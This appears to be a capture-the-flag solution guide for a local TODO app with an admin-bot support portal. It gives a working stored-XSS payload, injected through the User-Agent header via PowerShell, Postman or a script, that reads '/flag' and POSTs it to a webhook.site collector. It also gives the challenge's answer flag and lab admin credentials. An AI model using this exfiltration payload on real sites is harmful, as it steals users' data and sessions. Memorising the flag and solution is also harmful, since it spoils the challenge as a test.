# Quick Testing Guide

## Start Services

```bash
# Start TODO app and Redis
docker-compose -f docker-compose.local.yml up -d

# Start support portal (admin bot)
cd solution
python support_portal.py
```

## Verify Services

- TODO App: http://localhost:3123
- Support Portal: http://localhost:3124
- Redis: localhost:6379

## Execute Attack

### Method 1: Using PowerShell

```powershell
$headers = @{"User-Agent" = "<script>fetch('/flag').then(r=>r.text()).then(b=>fetch('https://webhook.site/YOUR-ID',{method:'POST',body:b}))</script>"}
Invoke-WebRequest -Uri http://localhost:3124/message -Method POST -Headers $headers -Body "message=help&pow=c8157e80ff474182f6ece337effe4962" -ContentType "application/x-www-form-urlencoded"
```

### Method 2: Using Python Script

```bash
cd solution
python sender.py --requestbin https://webhook.site/YOUR-ID http://localhost:3123
```

### Method 3: Using Postman

1. **Create POST Request**
   - URL: `http://localhost:3124/message`

2. **Headers Tab**
   - Key: `User-Agent`
   - Value: `<script>fetch('/flag').then(r=>r.text()).then(b=>fetch('https://webhook.site/YOUR-ID',{method:'POST',body:b}))</script>`

3. **Body Tab** (x-www-form-urlencoded)
   - `message`: `help`
   - `pow`: `c8157e80ff474182f6ece337effe4962`

4. **Send & Check Webhook**
   - Go to your webhook.site URL
   - Look for POST request with flag in body

## Expected Result

**Flag:** `CTF{please_keep_your_exploits_chained}`

## Troubleshooting

### No POST request in webhook?
- Check support portal is running on port 3124
- Verify docker containers are running: `docker ps`
- Check support portal logs for "[ADMIN BOT]" messages

### Can't access localhost:3123?
- Restart containers: `docker-compose -f docker-compose.local.yml restart`
- Check port not in use: `netstat -ano | findstr "3123"`

### Redis connection errors?
- Wait for health check: `docker ps` (should show "healthy")
- Check logs: `docker logs todolist-redis`

## Clean Up

```bash
# Stop everything
docker-compose -f docker-compose.local.yml down

# Remove orphan containers
docker-compose -f docker-compose.local.yml down --remove-orphans

# Clear Redis data
docker exec -it todolist-redis redis-cli FLUSHALL
```

## Admin Credentials

- **Email:** admin@todolist.dev
- **Password:** correct/horse/battery/staple/

You can login at http://localhost:3123/login to view the admin's TODO list after the attack.
